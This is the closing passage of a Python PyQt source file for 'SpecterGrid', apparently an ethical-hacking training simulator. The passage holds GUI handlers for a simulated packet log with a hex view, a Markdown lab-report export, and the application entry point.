    # -----------------------------------------------------------------
    def _toggle_hex_mode(self, checked: bool):
        self.show_hex_frames = checked
        self.btn_hex_toggle.setText("Hex Bytes: ON" if checked else "Hex Bytes: OFF")

    def _log_event(self, tag: str, color: str, message: str, proto_hdr: str = ""):
        ts = time.strftime("%H:%M:%S")
        entry = (
            f"<span style='color:#5B7390;'>[{ts}]</span> "
            f"<b style='color:{color};'>[{html.escape(tag)}]</b> "
            f"<span style='color:#D7E6F7;'>{html.escape(message)}</span>"
        )
        if self.show_hex_frames and proto_hdr:
            hex_block = html.escape(build_wireshark_hex_frame(proto_hdr, message))
            entry += f"<pre style='color:#5F87A8; margin:2px 0px 4px 8px; font-size:7.6pt;'>{hex_block}</pre>"

        self.sniffer_entries.append(entry)
        if len(self.sniffer_entries) > 100:
            self.sniffer_entries = self.sniffer_entries[-100:]
        self.sniffer_box.setHtml("<br>".join(self.sniffer_entries))
        sb = self.sniffer_box.verticalScrollBar()
        sb.setValue(sb.maximum())

    def _clear_sniffer(self):
        self.sniffer_entries.clear()
        self.sniffer_box.clear()

    def _export_report(self):
        mod = MODULES_DATA[self.current_mod]
        path, _ = QFileDialog.getSaveFileName(
            self,
            "Save CEH Lab Report",
            str(Path.home() / "Desktop" / f"SpecterGrid_Report_{mod['id']}.md"),
            "Markdown Report (*.md);;Text File (*.txt)",
        )
        if not path:
            return
        report = (
            f"# {APP_TITLE} — Lab Report\n\n"
            f"- **Module:** {mod['num']} // {mod['name']} ({mod['mitre']})\n"
            f"- **Current Mode:** {self.sim_mode.upper()}\n"
            f"- **Quiz Score:** {self.quiz_score} / {len(QUIZ_QUESTIONS)}\n\n"
            f"## Activity Log\n\n```text\n{self.sniffer_box.toPlainText()}\n```\n"
        )
        Path(path).write_text(report, encoding="utf-8")
        QMessageBox.information(self, "Saved", f"Saved report to:\n{path}")


# =====================================================================
# ENTRY POINT
# =====================================================================
def main():
    if os.name == "nt":
        try:
            ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID(APP_ID)
        except Exception:
            pass

    app = QApplication(sys.argv)
    app.setApplicationName("SpecterGrid")
    icon = build_app_icon()
    app.setWindowIcon(icon)

    window = SpecterGridWindow(icon)
    window.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()